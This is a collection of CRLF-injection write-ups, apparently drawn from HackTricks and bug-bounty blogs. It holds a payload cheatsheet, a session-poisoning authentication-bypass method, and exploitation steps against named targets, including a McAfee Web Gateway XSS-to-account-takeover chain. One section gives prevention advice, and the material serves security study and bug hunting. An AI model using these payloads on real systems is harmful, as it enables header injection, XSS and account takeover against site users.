# CRLF — Techniques

8 step-by-step write-ups.

## CHEATSHEET

**Target:** N/A (reference: HACKTRICKS)

[Cheatsheet from here](https://twitter.com/NinadMishra5/status/1650080604174667777)

```
1. HTTP Response Splitting
• /%0D%0ASet-Cookie:mycookie=myvalue (Check if the response is setting this cookie)

2. CRLF chained with Open Redirect
• //www.google.com/%2F%2E%2E%0D%0AHeader-Test:test2
• /www.google.com/%2E%2E%2F%0D%0AHeader-Test:test2
• /google.com/%2F..%0D%0AHeader-Test:test2
• /%0d%0aLocation:%20http://example.com

3. CRLF Injection to XSS
• /%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23
• /%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E

4. Filter Bypass
• %E5%98%8A = %0A = \u560a
• %E5%98%8D = %0D = \u560d
• %E5%98%BE = %3E = \u563e (>)
• %E5%98%BC = %3C = \u563c (<)
• Payload = %E5%98%8A%E5%98%8DSet-Cookie:%20test
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## XSS through HTTP Response Splitting

**Target:** N/A (reference: HACKTRICKS)

1. The application sets a custom header like this: `X-Custom-Header: UserInput`
2. The application fetches the value for `UserInput` from a query parameter, say "user_input". In scenarios lacking proper input validation and encoding, an attacker can craft a payload that includes the CRLF sequence, followed by malicious content.
3. An attacker crafts a URL with a specially crafted 'user_input': `?user_input=Value%0d%0a%0d%0a<script>alert('XSS')</script>`
   - In this URL, `%0d%0a%0d%0a` is the URL-encoded form of CRLFCRLF. It tricks the server into inserting a CRLF sequence, making the server treat the subsequent part as the response body.
4. The server reflects the attacker's input in the response header, leading to an unintended response structure where the malicious script is interpreted by the browser as part of the response body.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## How to Prevent CRLF / HTTP Header Injections in Web Applications

**Target:** N/A (reference: HACKTRICKS)

To mitigate the risks of CRLF (Carriage Return and Line Feed) or HTTP Header Injections in web applications, the following strategies are recommended:

1. **Avoid Direct User Input in Response Headers:** The safest approach is to refrain from incorporating user-supplied input directly into response headers.
2. **Encode Special Characters:** If avoiding direct user input is not feasible, ensure to employ a function dedicated to encoding special characters like CR (Carriage Return) and LF (Line Feed). This practice prevents the possibility of CRLF injection.
3. **Update Programming Language:** Regularly update the programming language used in your web applications to the latest version. Opt for a version that inherently disallows the injection of CR and LF characters within functions tasked with setting HTTP headers.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Pre-auth Session File Poisoning via CRLF

**Target:** N/A (reference: HACKTRICKS)

Some applications **persist session state before authentication completes** and later **reload the same session from disk** after additional requests. If attacker-controlled values from **headers**, **cookies**, or login parameters are written into that session file **without stripping `\r` / `\n`**, CRLF injection can become an **authentication bypass** instead of just response splitting.

Typical exploitation pattern:

1. A failed or incomplete login **creates a pre-auth session file** on disk.
2. The attacker finds a field that is later written to the session store, commonly a **Basic Authorization** value, a **session cookie subfield**, or another login-related attribute.
3. If the product uses a **structured session identifier** or cookie format, try **removing optional/expected segments** to force a weaker code path where attacker-controlled data is **not encoded/encrypted** before being persisted.
4. Inject raw CRLF so the serialized session becomes **multi-line**, allowing creation of extra trusted entries such as:

```text
user=root
cp_security_token=/cpsess...
tfa_verified=1
```

5. Trigger a **session reload / resume** path. If the parser trusts the poisoned session file, the attacker upgrades a pre-auth session into an authenticated or privileged one.

Quick notes for review and exploitation:

- Check whether the session store is **line-oriented** (`key=value` per line). These formats are especially sensitive to CRLF.
- Compare how the application handles a **freshly issued session cookie** versus a **malformed/truncated** version of the same cookie.
- If authentication is split across several requests, inspect whether the **same session identifier survives** from the failed login into the later privileged request.
- Newline injection into one field can be enough if the reload logic later trusts **presence of keys** such as `user`, `role`, `successful_external_auth_with_timestamp`, or `tfa_verified`.

Detection / triage ideas:

- Inspect pre-auth session files for **authenticated-only keys**.
- Flag session files whose `pass` or equivalent field became **multi-line**.
- Correlate **failed-login origins** with later session records containing valid security tokens or authenticated attributes.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CRLF injection confirmed with crlfuzz, exploited as a cookie bomb and a WAF-block ($500)

**Target:** Popular website behind Cloudflare (redacted)

**Severity/Bounty:** USD 500

1. Run `crlfuzz -u \"http://target\"` to spray CRLF payloads at the target's parameters/headers; a hit means injected `%0d%0a` reaches the response headers.
2. Confirm by injecting a benign header and reading it back in the response.
3. Impact scenario 1 - cookie bomb: inject thousands of `Set-Cookie: bomb=N` headers. The victim's browser accumulates them, every subsequent request to the domain carries an oversized cookie header, and the site becomes unusable for that user.
4. Impact scenario 2 - WAF block: inject a `Set-Cookie: crlf=attack` header that trips the Cloudflare WAF, so the victim is blocked from the site entirely.
5. Capture both PoCs (browser state + blocked response) and report; submitted 16 Nov 2021, paid $500 after re-triage.
Root cause: The application reflects user input into response headers without stripping CR/LF, so an attacker can inject arbitrary headers and Set-Cookie directives into the victim's response.

> Source: https://infosecwriteups.com/crlf-injection-xxx-how-was-it-possible-for-me-to-earn-a-bounty-with-the-cloudflare-waf-f581506f97f5

---

## MWG CVE-2022-1254: CRLF in the `p` parameter split the response, injected HTML, and the XSS changed the victim's email and phone for ATO

**Target:** McAfee Web Gateway (MWG) in front of an ASP.NET account portal

**Severity/Bounty:** Critical (bounty not stated)

1. On the login host, note the gateway leaks its vendor/version/path and that requests under `/mwg-internal/de5fs23hu73ds/` are handled internally (`CVE-2022-1254`, Ssos plugin `SetLoginToken`).
2. Craft `plugin?target=Ssos&action=SetLoginToken&v=v&c=c&p=p%0d%0a...` and put CRLF plus `Content-Type: text/html`, a `Content-Length`, a blank line, your HTML/JS, and a trailing `<!--` in `p` - the last part comments out the gateway's remaining headers.
3. The gateway answers with your HTML as the response body, i.e. reflected XSS on the victim host with no reflection point in the application itself.
4. Next, note that the account page changes email and phone without asking for the password, protected only by the `__VSTATE` ViewState CSRF token.
5. XSS body: XHR `GET /Modules/Administration/Users/EditUserPreferences.aspx?RU=/Default.aspx` with `responseType='document'`, read `document.getElementById("__VSTATE").value`, then POST the email/phone change with that token.
6. Send the XSS URL to the victim; once it runs, their email and phone belong to the attacker - trigger forgot-password and take over the account. Expect encoding pain: the payload sits in `p` inside a URL-encoded body, so parts need double encoding.
Root cause: The MWG internal plugin echoed the `p` parameter into response headers without filtering CRLF (CVE-2022-1254), enabling response splitting and HTML injection; the portal then allowed an email/phone change without a password, guarded only by a CSRF token the XSS could read.

> Source: https://medium.com/@mares.viktor/escalating-xss-with-crlf-to-account-takeover-without-stealing-the-session-token-a705e4363cf1

---

## A reflected header value gave CRLF injection, and removing the content-type turned the response into XSS

**Target:** Snapchat domain

**Severity/Bounty:** High (reflected XSS on a high-value domain)

1. On `target.com/api/users/id` the `id` segment is reflected in the `X-api` response header.
2. Put CRLF in it: `%0d%0aanything` - the header block is split and you control the following headers.
3. Now inject a content type: `%0d%0acontent-type:text/html;` is filtered (the server drops it), so instead REMOVE the content type entirely: `%0acontent-type:%0a%0a<html>`.
4. With no content type, the response should be sniffed as HTML - but it still rendered as text in the browser, and the reason was in front of us: the response carried `X-Content-Type-Options: nosniff`, which forbids sniffing.
5. Check that header on every CRLF candidate - if it is `nosniff`, the content-type must be set explicitly (and if the server strips your content-type, try a case or spacing variation such as `Content-Type` with a tab, or a duplicated header).
6. The chain to prove: reflected value -> CRLF -> injected `Content-Type: text/html` -> your HTML body in the response -> script execution in the victim's origin.
Root cause: The endpoint echoed a header value into the response headers without stripping CRLF, so response headers could be forged - and combined with the missing or stripped content type this turned into HTML/script injection.

> Source: https://medium.com/@a7med.ctf/crlf-to-xss-8059ceefd349

---

## CRLF on MSRC blog - Set-Cookie injection escalated to response-body spoofing

**Target:** msrc-blog.microsoft.com (MSRC)

**Severity/Bounty:** Medium severity (MSRC)

1. Visit https://msrc-blog.microsoft.com/ and probe the path for CRLF handling: append %0aSet-Cookie:whoami=ibro to the URL.
2. Observe the response: the injected Set-Cookie header appears in the server's response headers - CRLF injection confirmed.
3. Escalate beyond header injection: use further CRLF sequences to inject content into the response BODY - arbitrary text on the page (content spoofing), new headers, and even overwrite the response STATUS line.
4. Impact framing: arbitrary Set-Cookie (session fixation if the session cookie is not renewed at login; CSRF double-submit bypass if that pattern is used), XSS if the injected cookie value is reflected unencoded, and page-content spoofing.
5. Technique: (1) test %0a (LF alone) not just %0d%0a - many filters only strip the full CRLF pair; (2) the escalation ladder for CRLF is header injection -> body injection -> status-line control - demonstrate all three for severity; (3) blog/marketing sites on Microsoft's edge are still in MSRC scope - severity is graded on the injection's reach, not the site's glamour.

Root cause: The web server reflected URL path input into HTTP response headers without stripping LF characters (%0a), allowing injection of arbitrary headers, body content and status-line manipulation.

> Source: https://ibrahimxss.medium.com/discovering-a-crlf-injection-vulnerability-my-journey-into-the-msrc-blog-website-5285169adddb
